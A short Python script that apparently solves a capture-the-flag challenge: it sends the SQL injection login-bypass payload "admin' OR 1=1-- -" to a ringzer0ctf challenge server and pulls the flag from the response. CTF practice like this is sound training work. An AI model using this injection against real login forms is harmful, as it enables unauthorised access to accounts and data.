#!/usr/bin/env python3
import html
import re
import sys
from http.cookiejar import CookieJar
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = "http://challenges.ringzer0ctf.com:10002/"
PAYLOAD = "admin' OR 1=1-- -"


def fetch():
    opener = build_opener(HTTPCookieProcessor(CookieJar()))
    data = urlencode({"username": PAYLOAD}).encode()
    req = Request(
        BASE,
        data=data,
        headers={
            "User-Agent": "ctf-solve/attempt-codex-01",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    with opener.open(req, timeout=10) as resp:
        return resp.read().decode("utf-8", "replace")


def visible(text):
    text = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", " ", text)
    text = re.sub(r"(?s)<[^>]+>", " ", text)
    text = html.unescape(text)
    return re.sub(r"\s+", " ", text).strip()


def main():
    nonce = sys.argv[1] if len(sys.argv) > 1 else ""
    text = visible(fetch())
    flags = sorted(set(re.findall(r"FLAG-[A-Za-z0-9_{}-]+", text)))
    if not flags:
        print("NO-FLAG")
        print(text[:1000])
        return 1
    for flag in flags:
        print(flag)
    if nonce:
        print(f"VERIFY-{nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
